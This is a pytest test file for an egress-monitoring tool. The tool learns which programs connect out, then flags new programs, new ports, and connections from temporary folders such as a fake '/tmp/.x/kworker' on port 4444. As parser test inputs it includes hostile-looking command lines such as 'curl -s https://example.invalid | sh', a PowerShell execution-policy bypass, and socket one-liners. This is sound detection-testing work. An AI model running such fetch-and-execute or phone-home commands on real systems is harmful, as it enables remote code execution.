"""Egress watch: programs that connect out, learned, and the first time a new one does."""
from __future__ import annotations

import json
import os
import socket
import subprocess
import sys

import pytest

from megalodon import egress_watch as ew
from megalodon import response_engine as re_
from test_process_network import proc, row, tables

linux = pytest.mark.skipif(not sys.platform.startswith("linux"), reason="reads /proc")
ME = ("192.168.1.5", 50000)


def stat_line(root, pid, start):
    fields = ["S", "1"] + ["0"] * 17 + [str(start)]
    (root / f"proc/{pid}/stat").write_text(f"{pid} (prog) {' '.join(fields)} 0 0\n")


@pytest.fixture
def host(tmp_path):
    tables(tmp_path, tcp=[
        row(ME, ("151.101.1.69", 443), "01", 701),         # the package manager, known
        row(("192.168.1.5", 50001), ("140.82.112.3", 22), "01", 702),   # ssh to a public host
        row(("192.168.1.5", 50002), ("127.0.0.1", 8080), "01", 703),    # loopback: not outgoing
        row(("0.0.0.0", 22), ("0.0.0.0", 0), "0A", 704),                # a listener: not outgoing
        row(("192.168.1.5", 50003), ("192.168.1.1", 53), "01", 705),    # LAN: off by default
    ])
    proc(tmp_path, 100, "/usr/lib/apt/methods/https", [701], cmdline=b"/usr/lib/apt/methods/https\0")
    proc(tmp_path, 101, "/usr/bin/ssh", [702, 705], cmdline=b"ssh\0host\0")
    proc(tmp_path, 102, "/usr/bin/curl", [703], cmdline=b"curl\0localhost:8080\0")
    for pid, start in ((100, 5000), (101, 6000), (102, 7000)):
        stat_line(tmp_path, pid, start)
    return tmp_path


def add_connection(root, inode, remote, pid, exe, cmdline, start=9000, deleted=False):
    with open(root / "proc/net/tcp", "a") as table:
        table.write(row(("192.168.1.5", 51000 + inode % 1000), remote, "02", inode))
    proc(root, pid, exe + (" (deleted)" if deleted else ""), [inode], cmdline=cmdline)
    stat_line(root, pid, start)


def rules(report):
    return sorted((f["rule_id"], f["program"], f["port"]) for f in report["findings"])


def test_learned_programs_are_quiet_and_new_ones_are_reported(host, tmp_path):
    manifest = tmp_path / "egress.json"
    result = ew.learn(manifest, root=str(host))
    assert result["programs"] == 2 and oct(manifest.stat().st_mode & 0o777) == "0o600"
    assert sorted(ew.read(manifest)["programs"]) == ["/usr/bin/ssh", "/usr/lib/apt/methods/https"]
    assert ew.check(manifest, root=str(host))["findings"] == []
    add_connection(host, 801, ("93.184.215.50", 8443), 200, "/opt/vendor/agent", b"/opt/vendor/agent\0")
    add_connection(host, 802, ("93.184.215.51", 4444), 201, "/tmp/.x/kworker", b"kworker\0")
    add_connection(host, 803, ("140.82.112.3", 2222), 202, "/usr/bin/ssh", b"ssh\0-p\0002222\0h\0")
    add_connection(host, 804, ("93.184.216.7", 443), 203, "/usr/bin/python3.12",
                   b"/usr/bin/python3.12\0/home/u/.cache/sync.py\0")
    report = ew.check(manifest, root=str(host))
    assert rules(report) == [
        ("NEW_OUTBOUND_PORT", "/usr/bin/ssh", 2222),
        ("NEW_OUTBOUND_PROGRAM", "/opt/vendor/agent", 8443),
        ("NEW_OUTBOUND_PROGRAM", "/tmp/.x/kworker", 4444),
        ("NEW_OUTBOUND_PROGRAM", "/usr/bin/python3.12 /home/u/.cache/sync.py", 443),
        ("OUTBOUND_FROM_TEMPORARY", "/tmp/.x/kworker", 4444)]
    temporary = next(f for f in report["findings"] if f["rule_id"] == "OUTBOUND_FROM_TEMPORARY")
    assert temporary["severity"] == "HIGH" and temporary["evidence"]["processes"] == [
        {"program": "/tmp/.x/kworker", "pid": 201, "start": 9000}]


def test_a_script_is_its_own_program_and_temporary_programs_are_never_learned(host, tmp_path):
    manifest = tmp_path / "egress.json"
    add_connection(host, 811, ("93.184.216.7", 443), 210, "/usr/bin/python3.12",
                   b"/usr/bin/python3.12\0/opt/app/backup.py\0")
    add_connection(host, 812, ("93.184.215.9", 443), 211, "/dev/shm/x", b"x\0")
    ew.learn(manifest, root=str(host))
    learned = ew.read(manifest)["programs"]
    assert "/usr/bin/python3.12 /opt/app/backup.py" in learned and "/dev/shm/x" not in learned
    add_connection(host, 813, ("93.184.216.7", 443), 212, "/usr/bin/python3.12",
                   b"/usr/bin/python3.12\0/tmp/stage2.py\0")
    assert rules(ew.check(manifest, root=str(host))) == [
        ("NEW_OUTBOUND_PROGRAM", "/dev/shm/x", 443),
        ("NEW_OUTBOUND_PROGRAM", "/usr/bin/python3.12 /tmp/stage2.py", 443),
        ("OUTBOUND_FROM_TEMPORARY", "/dev/shm/x", 443),
        ("OUTBOUND_FROM_TEMPORARY", "/usr/bin/python3.12 /tmp/stage2.py", 443)]



def test_a_temporary_script_named_through_dotdot_is_temporary_and_keeps_its_name():
    """`python3 /usr/lib/../../tmp/stage2.py` runs a script in /tmp; it read as a script in /usr/lib. The name is
    kept as written: `..` folded across a link (/home/u/link leading into /tmp) could name an installed file."""
    run = dict(path="/usr/bin/python3.12", argv=["python3", "/usr/lib/../../tmp/stage2.py"], cwd="/")

    def temporary(script):
        return ew._temporary(dict(executable="/usr/bin/python3.12", deleted=False, script=script))

    assert ew.script(run) == "/usr/lib/../../tmp/stage2.py" and temporary(ew.script(run))
    relative = ew.script(dict(run, argv=["python3", "../../tmp/x.py"], cwd="/usr/lib"))
    assert relative == "/usr/lib/../../tmp/x.py" and temporary(relative)
    linked = ew.script(dict(run, argv=["python3", "link/../../../usr/bin/x.py"], cwd="/home/u"))
    assert linked == "/home/u/link/../../../usr/bin/x.py"
    assert ew.script(dict(run, argv=["python3", "./backup.py"], cwd="/opt/app")) == "/opt/app/backup.py"
    assert not temporary(ew.script(dict(run, argv=["python3", "/opt/app/backup.py"])))
    # A `..` inside a temporary folder stays there: a link planted there (/tmp/l leading to /tmp/a/b) makes
    # /tmp/l/../../usr/x.py the file /tmp/usr/x.py.
    for argv, cwd in ((["python3", "/tmp/l/../../usr/x.py"], "/"), (["python3", "../../usr/x.py"], "/tmp/l")):
        planted = ew.script(dict(run, argv=argv, cwd=cwd))
        assert planted == "/tmp/l/../../usr/x.py" and temporary(planted)


def test_allow_names_a_full_path_and_needs_a_learned_baseline(host, tmp_path):
    """`egress allow firefox` said it worked and matched nothing; on a machine that had not learned, it wrote a
    baseline of one program, so egress read as set up and every other program was new to it."""
    manifest = tmp_path / "egress.json"
    with pytest.raises(ew.EgressError, match="egress learn first"):
        ew.allow(manifest, "/opt/vendor/agent")
    with pytest.raises(ew.EgressError, match="egress learn first"):
        ew.allow(manifest, destination="tcp/443@203.0.113.0/24")
    assert not manifest.exists()
    ew.learn(manifest, root=str(host))
    for bare in ("firefox", "relative/agent", "[container] curl", ""):
        with pytest.raises(ew.EgressError):
            ew.allow(manifest, bare)
    for named in ("/opt/vendor/agent", "/usr/bin/node /opt/app/agent.js", "[container] /usr/bin/curl"):
        assert ew.allow(manifest, named)["program"] == named
    assert set(ew.read(manifest)["programs"]) >= {"/opt/vendor/agent", "[container] /usr/bin/curl"}


def test_an_allowed_port_is_one_a_connection_can_use(host, tmp_path):
    """`--port tcp/70000` and `tcp/0` were kept as allowed ports no connection can have; `tcp/0443` was kept as
    written and never matched tcp/443; a port such as `tcp/²` was kept, and in a destination stopped allow with a
    traceback."""
    manifest = tmp_path / "egress.json"
    ew.learn(manifest, root=str(host))
    for port in ("tcp/0", "tcp/70000", "udp/-1", "tcp/²", "tcp/", "TCP/443"):
        with pytest.raises(ew.EgressError, match="a port is written"):
            ew.allow(manifest, "/opt/vendor/agent", port=port)
    assert "/opt/vendor/agent" not in ew.read(manifest)["programs"]
    assert ew.allow(manifest, "/opt/vendor/agent", port="tcp/0443")["ports"] == ["tcp/443"]
    assert ew.allow(manifest, "/opt/vendor/agent", port="udp/65535")["ports"] == ["tcp/443", "udp/65535"]
    with pytest.raises(ew.EgressError, match="a destination is written"):
        ew.allow(manifest, destination="tcp/²@203.0.113.0/24")


def test_allow_and_a_watch_that_reloads_the_baseline(host, tmp_path):
    manifest = tmp_path / "egress.json"
    ew.learn(manifest, root=str(host))
    add_connection(host, 821, ("93.184.215.70", 8443), 220, "/opt/vendor/agent", b"agent\0")
    found = []
    watcher = ew.Watcher(manifest, found.append, root=str(host))
    watcher.poll()
    watcher.poll()
    assert [f["rule_id"] for f in found] == ["NEW_OUTBOUND_PROGRAM"], "reported once, not every poll"
    ew.allow(manifest, "/opt/vendor/agent", "tcp/8443")
    found.clear()
    watcher.last.clear()
    watcher.poll()
    assert found == [], "the watch picked up the allowed program without a restart"
    with pytest.raises(ew.EgressError, match="tcp/443"):
        ew.allow(manifest, "/opt/vendor/agent", "443")
    os.chmod(manifest, 0o644)
    with pytest.raises(ew.EgressError, match="mode-600"):
        ew.check(manifest, root=str(host))


def test_private_destinations_only_when_asked(host, tmp_path):
    manifest = tmp_path / "egress.json"
    ew.learn(manifest, root=str(host), include_private=True)
    assert "tcp/53" in ew.read(manifest)["programs"]["/usr/bin/ssh"]["ports"]
    add_connection(host, 831, ("192.168.1.40", 445), 230, "/usr/bin/smbclient", b"smbclient\0")
    found = ew.check(manifest, root=str(host))["findings"]
    assert [(f["rule_id"], f["severity"]) for f in found] == [("NEW_OUTBOUND_PROGRAM", "MEDIUM")]


@linux
def test_a_real_connection_is_matched_to_its_program(tmp_path, monkeypatch):
    # Loopback stands in for the internet here; the socket tables and descriptors are real.
    monkeypatch.setattr(ew, "_scope", lambda address: "public")
    with socket.socket() as server:
        server.bind(("127.0.0.1", 0))
        server.listen(4)
        port = server.getsockname()[1]
        manifest = tmp_path / "egress.json"
        ew.learn(manifest)
        script = tmp_path / "phone_home.py"
        script.write_text("import socket, sys, time\n"
                          f"s = socket.create_connection(('127.0.0.1', {port}))\n"
                          "print('up', flush=True)\ntime.sleep(5)\n")
        child = subprocess.Popen([sys.executable, str(script)], stdout=subprocess.PIPE, text=True)
        try:
            assert child.stdout.readline().strip() == "up"
            accepted, _ = server.accept()
            report = ew.check(manifest)
        finally:
            child.kill()
            child.wait()
        accepted.close()
    mine = [f for f in report["findings"] if f["evidence"]["processes"][0]["pid"] == child.pid]
    # The script sits in a temporary folder, so it is also a dropped tool.
    assert sorted((f["rule_id"], f["port"]) for f in mine) == [("NEW_OUTBOUND_PROGRAM", port),
                                                               ("OUTBOUND_FROM_TEMPORARY", port)]
    assert not [f for f in report["findings"] if f["port"] != port and f["address"] == "127.0.0.1"
                and f["evidence"]["processes"][0]["pid"] == os.getpid()], "the accepted side is not outgoing"
    assert mine[0]["program"] == f"{os.path.realpath(sys.executable)} {script}" or \
        mine[0]["program"].endswith(str(script))


def test_findings_reach_the_response_engine(host, tmp_path):
    manifest = tmp_path / "egress.json"
    ew.learn(manifest, root=str(host))
    add_connection(host, 841, ("93.184.215.51", 4444), 240, "/tmp/.x/kworker", b"kworker\0", start=424242)
    signals = re_.egress_signals(ew.check(manifest, root=str(host)))
    policy = tmp_path / "policy.toml"
    re_.write_default_policy(policy)
    re_.run(policy_path=policy, ledger=tmp_path / "ledger.jsonl", state_path=tmp_path / "state.json",
            signals=signals, protected=set())
    decisions = [json.loads(line) for line in (tmp_path / "ledger.jsonl").read_text().splitlines()]
    assert {d["playbook"] for d in decisions} == {"dropped-tool-phoning-home", "new-outbound-program"}
    planned = {(a["action"], a["target"], a["status"]) for d in decisions for a in d["actions"]}
    assert ("suspend_process", "240@424242:/tmp/.x/kworker", "would_apply") in planned
    assert any(a == "block_address" and t == "93.184.215.51" for a, t, _ in planned)


def test_cli(host, tmp_path, capsys, monkeypatch):
    from megalodon.cli import main
    real = ew.observe
    monkeypatch.setattr(ew, "observe", lambda root="/", **kw: real(str(host), **kw))
    manifest = tmp_path / "egress.json"

    def code(*argv):
        with pytest.raises(SystemExit) as exit_:
            main(list(argv))
        return exit_.value.code
    assert code("egress", "learn", "--manifest", str(manifest)) == 0
    assert code("egress", "check", "--manifest", str(manifest)) == 0
    add_connection(host, 851, ("93.184.215.9", 443), 250, "/opt/new", b"new\0")
    capsys.readouterr()
    assert code("egress", "check", "--manifest", str(manifest)) == 1
    assert json.loads(capsys.readouterr().out)["findings"][0]["rule_id"] == "NEW_OUTBOUND_PROGRAM"
    assert code("egress", "allow", "--manifest", str(manifest), "/opt/new") == 0
    assert code("egress", "check", "--manifest", str(manifest)) == 0
    assert code("egress", "check", "--manifest", str(tmp_path / "none.json")) == 2


def test_cli_watch_uses_the_configured_watchlist_before_dispatch(tmp_path, monkeypatch):
    from megalodon import cli

    watchlist = tmp_path / "selected.watchlist"
    watchlist.write_text("203.0.113.9 # selected-input\n", encoding="utf-8")
    settings = tmp_path / "selected.toml"
    settings.write_text(f'[threat_detection]\nwatchlist_path = "{watchlist.as_posix()}"\n', encoding="utf-8")
    received = []

    class Watcher:
        def __init__(self, manifest, emit, **kwargs):
            received.append(kwargs["watchlist"].match("203.0.113.9"))

        def run(self, stop):
            received.append("dispatched")

    monkeypatch.setattr(ew, "Watcher", Watcher)
    with pytest.raises(SystemExit) as result:
        cli.main(["egress", "watch", "--no-names", "--config", str(settings),
                  "--manifest", str(tmp_path / "unused.json")])
    assert result.value.code == 0
    assert received == [("203.0.113.9", "selected-input"), "dispatched"]


def test_review_gaps_scripts_by_working_folder_inbound_and_the_ingest_pipe(host, tmp_path):
    manifest = tmp_path / "egress.json"
    # A script started by a relative name is identified by its working folder.
    add_connection(host, 901, ("93.184.216.7", 443), 300, "/usr/bin/python3.12", b"python3\0backup.py\0")
    os.symlink("/opt/app", host / "proc/300/cwd")
    ew.learn(manifest, root=str(host))
    assert "/usr/bin/python3.12 /opt/app/backup.py" in ew.read(manifest)["programs"]
    add_connection(host, 902, ("93.184.216.7", 443), 301, "/usr/bin/python3.12", b"python3\0sync.py\0")
    os.symlink("/home/u/.cache", host / "proc/301/cwd")
    add_connection(host, 903, ("93.184.216.7", 443), 302, "/usr/bin/python3.12", b"python3\0-m\0http.client\0")
    found = rules(ew.check(manifest, root=str(host)))
    assert ("NEW_OUTBOUND_PROGRAM", "/usr/bin/python3.12 /home/u/.cache/sync.py", 443) in found
    assert ("NEW_OUTBOUND_PROGRAM", "/usr/bin/python3.12 -m http.client", 443) in found
    # A connection a local server accepted is inbound, even though it is established.
    with open(host / "proc/net/tcp", "a") as table:
        table.write(row(("0.0.0.0", 8443), ("0.0.0.0", 0), "0A", 904))
        table.write(row(("192.168.1.5", 8443), ("93.184.216.99", 55123), "01", 905))
    proc(host, 303, "/usr/sbin/nginx", [904, 905], cmdline=b"nginx\0")
    stat_line(host, 303, 9100)
    assert not [f for f in ew.check(manifest, root=str(host))["findings"] if f["program"] == "/usr/sbin/nginx"]
    # Through the documented pipe, the destination survives and the address block is planned.
    add_connection(host, 906, ("93.184.216.51", 4444), 304, "/tmp/.x/kworker", b"kworker\0", start=77)
    line = json.dumps(next(f for f in ew.check(manifest, root=str(host))["findings"]
                           if f["rule_id"] == "OUTBOUND_FROM_TEMPORARY" and f["port"] == 4444))
    signals, refused = re_.ingest_signals([line], re_._now())
    policy = tmp_path / "policy.toml"
    re_.write_default_policy(policy)
    re_.run(policy_path=policy, ledger=tmp_path / "ledger.jsonl", state_path=tmp_path / "state.json",
            signals=signals, protected=set())
    decision = json.loads((tmp_path / "ledger.jsonl").read_text().splitlines()[0])
    assert refused == 0 and ("block_address", "93.184.216.51") in {(a["action"], a["target"])
                                                                   for a in decision["actions"]}


def test_learning_sums_unmatched_connections_over_its_scans_in_one_gap(tmp_path, monkeypatch):
    """Each scan says how many connections no program was found for: an hour of learning gave one line per count."""
    said = iter([["3 outgoing connections could not be matched to a program", "/net/tcp could not be read"],
                 ["5 outgoing connections could not be matched to a program"], [],
                 ["/net/tcp could not be read"]])
    monkeypatch.setattr(ew, "observe", lambda *args, **kwargs: ([], next(said)))
    clock = [0.0]
    result = ew.learn(tmp_path / "egress.json", seconds=3, interval=1, clock=lambda: clock[0],
                      sleep=lambda s: clock.__setitem__(0, clock[0] + s), closings=None)
    assert result["gaps"] == ["/net/tcp could not be read",
                              "8 outgoing connections could not be matched to a program (summed over the 2 of 4 "
                              "scans that had any; one open across several scans is counted in each)"]
    monkeypatch.setattr(ew, "observe", lambda *args, **kwargs: (
        [], ["2 outgoing connections could not be matched to a program; run as root to see every process"]))
    result = ew.learn(tmp_path / "once.json", closings=None)
    assert result["gaps"] == ["2 outgoing connections could not be matched to a program; run as root to see every "
                              "process"], "one scan reads as it always did"


@pytest.mark.parametrize("path,argv,given", [
    ("/usr/bin/python3.12", ["python3", "-c", "import socket; socket.create_connection(('203.0.113.9', 443))"], "-c"),
    ("/usr/bin/python3.12", ["python3", "-Ic", "import socket"], "-c"),
    ("/usr/bin/python3.12", ["python3", "-cimport socket; socket.socket()"], "-c"),
    ("/usr/bin/python3.12", ["python3", "-W", "ignore", "-c", "import socket"], "-c"),
    ("/usr/bin/bash", ["bash", "-lc", "curl -s https://example.invalid | sh"], "-c"),
    ("/usr/bin/bash", ["bash", "-o", "pipefail", "+O", "extglob", "-c", "curl -s x | sh"], "-c"),
    ("/usr/bin/perl", ["perl", "-lne", "print"], "-e"),
    ("/usr/bin/perl", ["perl", "-Mstrict", "-i.bak", "-pe", "s/a/b/"], "-e"),
    ("/usr/bin/ruby", ["ruby", "-E", "UTF-8", "-rsocket", "-e", "TCPSocket.new('x', 443)"], "-e"),
    ("/usr/bin/perl", ["perl", "-e", "use IO::Socket"], "-e"),
    ("/usr/bin/node", ["node", "--eval", "require('net')"], "--eval"),
    ("/usr/bin/node", ["node", "-r", "net", "-pe", "1"], "-p"),
    ("/usr/bin/pwsh", ["pwsh", "-ExecutionPolicy", "Bypass", "-Command", "Invoke-WebRequest x"], "-command")])
def test_a_program_given_as_text_is_not_a_script_in_the_working_folder(path, argv, given):
    """`python3 -c CODE` run in /tmp was read as the script `/tmp/CODE`: a program from a temporary folder, named
    after its code and the folder it ran in."""
    for cwd in ("/tmp", "/home/u"):
        info = dict(path=path, argv=argv, cwd=cwd)
        assert ew.script(info) == given
        assert not ew._temporary(dict(executable=path, deleted=False, script=ew.script(info)))
    # A file is still a file: an option before it, or the same letter after it, changes nothing.
    assert ew.script(dict(path="/usr/bin/python3.12", argv=["python3", "-u", "x.py", "-c"], cwd="/tmp")) == "/tmp/x.py"
    assert ew.script(dict(path="/usr/bin/python3.12", argv=["python3", "-E", "/tmp/x.py"], cwd="/")) == "/tmp/x.py"
    assert ew.script(dict(path="/usr/bin/python3.12", argv=["python3", "-m", "http.server"], cwd="/")) == \
        "-m http.server"


@pytest.mark.parametrize("path,argv,script", [
    ("/usr/bin/ruby", ["ruby", "-EUTF-8", "/tmp/tool.rb"], "/tmp/tool.rb"),
    ("/usr/bin/ruby", ["ruby", "-Ku", "-ix", "/tmp/tool.rb"], "/tmp/tool.rb"),
    ("/usr/bin/python3.12", ["python3", "-Wonce", "/tmp/tool.py"], "/tmp/tool.py"),
    ("/usr/bin/python3.12", ["python3", "-Xfrozen_modules=off", "/tmp/tool.py"], "/tmp/tool.py"),
    ("/usr/bin/perl", ["perl", "-Mcharnames=:full", "/tmp/tool.pl"], "/tmp/tool.pl"),
    ("/usr/bin/lua5.4", ["lua5.4", "-lsocket", "/tmp/tool.lua"], "/tmp/tool.lua"),
    ("/usr/bin/php8.3", ["php8.3", "-dmemory_limit=-1", "/tmp/tool.php"], "/tmp/tool.php"),
    ("/usr/bin/python3.12", ["python3", "-m", "pytest", "-c", "setup.cfg"], "-m pytest")])
def test_a_value_given_to_another_option_is_not_the_option_that_gives_code(path, argv, script):
    """The letters of an option's value (`-Wonce` holds a c, `-EUTF-8` an E) are not options: the script is
    still the file, and a script run from /tmp still runs from there."""
    info = dict(path=path, argv=argv, cwd="/home/u")
    assert ew.script(info) == script
    if script.startswith("/tmp/"):
        assert ew._temporary(dict(executable=path, deleted=False, script=script))


@pytest.mark.parametrize("path,argv,script", [
    ("/usr/bin/python3.12", ["python3", "-W", "error", "/tmp/tool.py"], "/tmp/tool.py"),
    ("/usr/bin/python3.12", ["python3", "-X", "dev", "/tmp/tool.py"], "/tmp/tool.py"),
    ("/usr/bin/python3.12", ["python3", "--check-hash-based-pycs", "never", "/tmp/tool.py"], "/tmp/tool.py"),
    ("/usr/bin/perl", ["perl", "-I", "/usr/share/perl5", "/tmp/tool.pl"], "/tmp/tool.pl"),
    ("/usr/bin/ruby", ["ruby", "-E", "UTF-8", "-r", "socket", "/tmp/tool.rb"], "/tmp/tool.rb"),
    ("/usr/bin/dash", ["sh", "-o", "errexit", "/tmp/tool.sh"], "/tmp/tool.sh"),
    ("/usr/bin/bash", ["bash", "--rcfile", "/etc/bash.bashrc", "/tmp/tool.sh"], "/tmp/tool.sh"),
    ("/usr/bin/node", ["node", "-r", "dotenv/config", "/tmp/tool.js"], "/tmp/tool.js"),
    # node's own options take their value apart as well (node 22 ran the script after each of these).
    ("/usr/bin/node", ["node", "--env-file", ".env", "/tmp/tool.js"], "/tmp/tool.js"),
    ("/usr/bin/node", ["node", "--disable-warning", "ExperimentalWarning", "/tmp/tool.js"], "/tmp/tool.js"),
    ("/usr/bin/node", ["node", "--report-directory", "/var/tmp", "--unhandled-rejections", "strict",
                       "/tmp/tool.js"], "/tmp/tool.js"),
    ("/usr/bin/node", ["node", "--inspect-port", "9300", "--max-http-header-size=16384", "/tmp/tool.js"],
     "/tmp/tool.js"),
    # ... in either spelling, since node takes "_" for "-" in its option names (node 22 ran the script after each).
    ("/usr/bin/node", ["node", "--env_file", ".env", "/tmp/tool.js"], "/tmp/tool.js"),
    ("/usr/bin/node", ["node", "--inspect_port", "9300", "/tmp/tool.js"], "/tmp/tool.js"),
    # bun 1.4 takes its own options' values apart too, but skips node's that it does not have, and has no -C.
    ("/root/.bun/bin/bun", ["bun", "--env-file", ".env", "--cwd", "/srv", "/tmp/tool.js"], "/tmp/tool.js"),
    ("/root/.bun/bin/bun", ["bun", "-d", "DEBUG:1", "--preload", "./setup.js", "/tmp/tool.js"], "/tmp/tool.js"),
    ("/root/.bun/bin/bun", ["bun", "--input-type", "/tmp/tool.js", "/tmp/other.js"], "/tmp/tool.js"),
    ("/root/.bun/bin/bun", ["bun", "--inspect", "/tmp/tool.js", "/tmp/other.js"], "/tmp/tool.js"),
    ("/usr/bin/php8.3", ["php8.3", "-f", "/tmp/tool.php"], "/tmp/tool.php"),
    ("/usr/bin/pwsh", ["pwsh", "-NoProfile", "-File", "/tmp/tool.ps1"], "/tmp/tool.ps1"),
    # ruby 3.3 and php 8.3 take their long options' values apart too (each ran the script after these).
    ("/usr/bin/ruby", ["ruby", "--disable", "gems", "/tmp/tool.rb"], "/tmp/tool.rb"),
    ("/usr/bin/ruby", ["ruby", "--encoding", "UTF-8", "--backtrace-limit", "5", "/tmp/tool.rb"], "/tmp/tool.rb"),
    ("/usr/bin/php8.3", ["php8.3", "--define", "memory_limit=1G", "/tmp/tool.php"], "/tmp/tool.php"),
    ("/usr/bin/php8.3", ["php8.3", "--php-ini", "/etc/php.ini", "--file", "/tmp/tool.php", "x"], "/tmp/tool.php"),
    # php -S HOST:PORT serves the router script after it.
    ("/usr/bin/php8.3", ["php8.3", "-S", "0.0.0.0:8080", "/tmp/router.php"], "/tmp/router.php"),
    ("/usr/bin/php8.3", ["php8.3", "--server", "0.0.0.0:8080", "/tmp/router.php"], "/tmp/router.php"),
    # php's code options give a program as text, not a script.
    ("/usr/bin/php8.3", ["php8.3", "--run", "echo 1;"], "--run"),
    ("/usr/bin/php8.3", ["php8.3", "-B", "echo 1;", "-F", "/tmp/tool.php"], "-B"),
    ("/usr/bin/php8.3", ["php8.3", "-R", "echo $argn;"], "-R"),
    # What follows the script is its own: a `-m` there does not make it a module.
    ("/usr/bin/python3.12", ["python3", "/tmp/tool.py", "-m", "http.server"], "/tmp/tool.py"),
    ("/usr/bin/python3.12", ["python3", "-mhttp.server"], "-m http.server"),
    ("/usr/bin/python3.12", ["python3", "-X", "dev", "-m", "http.server"], "-m http.server"),
    ("/usr/bin/python3.12", ["python3", "-", "/tmp/tool.py"], None),
    # A shell, unlike an interpreter, takes a lone `-` as the end of its options: the file after it is run.
    ("/usr/bin/bash", ["bash", "-", "/tmp/tool.sh"], "/tmp/tool.sh"),
    ("/usr/bin/dash", ["sh", "-e", "-", "/tmp/tool.sh"], "/tmp/tool.sh"),
    ("/usr/bin/bash", ["bash", "-"], None)])
def test_an_option_with_its_value_apart_is_not_the_script(path, argv, script):
    """`python3 -W error /tmp/tool.py` runs /tmp/tool.py, not a file named `error` in the working folder, and
    `perl -I /usr/share/perl5 /tmp/tool.pl` runs /tmp/tool.pl, not an installed folder: an option's value given as
    the next argument is not the script, and a script run from /tmp is still temporary."""
    info = dict(path=path, argv=argv, cwd="/home/u")
    assert ew.script(info) == script
    assert ew._temporary(dict(executable=path, deleted=False, script=script)) == (script or "").startswith("/tmp/")


@pytest.mark.parametrize("path,argv,script", [
    # bash and dash given -s read their commands from standard input: what follows is only $1, $2.
    ("/usr/bin/bash", ["bash", "-s", "/srv/app/backup.sh"], None),
    ("/usr/bin/bash", ["bash", "-s", "--", "/srv/app/backup.sh"], None),
    ("/usr/bin/bash", ["bash", "-s", "-", "/srv/app/backup.sh"], None),
    ("/usr/bin/bash", ["bash", "-ls", "/srv/app/backup.sh"], None),
    ("/usr/bin/bash", ["bash", "-e", "-o", "pipefail", "-s", "/srv/app/backup.sh"], None),
    ("/usr/bin/dash", ["sh", "-s", "/srv/app/backup.sh"], None),
    # bash takes +s as -s; dash's +s turns -s off, and the file is run.
    ("/usr/bin/bash", ["bash", "+s", "/srv/app/backup.sh"], None),
    ("/usr/bin/dash", ["sh", "+s", "/srv/app/backup.sh"], "/srv/app/backup.sh"),
    ("/usr/bin/dash", ["sh", "-s", "+s", "/srv/app/backup.sh"], "/srv/app/backup.sh"),
    # -c wins over -s, whichever comes first.
    ("/usr/bin/bash", ["bash", "-s", "-c", "curl -s https://example.invalid | sh"], "-c"),
    ("/usr/bin/dash", ["sh", "-sc", "curl -s https://example.invalid | sh"], "-c"),
    # -s after the file is the script's own argument.
    ("/usr/bin/bash", ["bash", "/srv/app/backup.sh", "-s"], "/srv/app/backup.sh"),
    # An interpreter's -s (perl's switch parsing, Python's no user site) does not read standard input so.
    ("/usr/bin/perl", ["perl", "-s", "/srv/app/tool.pl"], "/srv/app/tool.pl"),
    ("/usr/bin/python3.12", ["python3", "-s", "/srv/app/tool.py"], "/srv/app/tool.py")])
def test_a_shell_given_s_runs_what_it_reads_not_the_file_named(path, argv, script):
    """`echo CODE | bash -s /srv/app/backup.sh` runs CODE, with /srv/app/backup.sh as $1: taken for the file, it
    would wear the name of a reviewed script and be judged as that script is."""
    assert ew.script(dict(path=path, argv=argv, cwd="/home/u")) == script


def test_a_shell_reading_standard_input_is_not_the_learned_script_it_names():
    """The program a connection was learned for is not the one a shell reading its standard input is taken for."""
    learned = ew.identity(dict(path="/usr/bin/bash", argv=["bash", "/srv/app/backup.sh"], cwd="/"))
    fed = ew.identity(dict(path="/usr/bin/bash", argv=["bash", "-s", "/srv/app/backup.sh"], cwd="/"))
    assert learned == "/usr/bin/bash /srv/app/backup.sh" and fed == "/usr/bin/bash"


def test_the_list_of_learned_destinations_stops_at_4096():
    listed = [f"tcp/{port}@203.0.113.0/24" for port in range(1, 4096)]
    baseline = dict(destinations=sorted(listed))
    new = dict(protocol="tcp", port=5000, address="198.51.100.7")
    assert ew.record_destination(baseline, new) is True and len(baseline["destinations"]) == 4096
    full = list(baseline["destinations"])
    assert ew.record_destination(baseline, dict(new, port=5001)) is False
    assert baseline["destinations"] == full
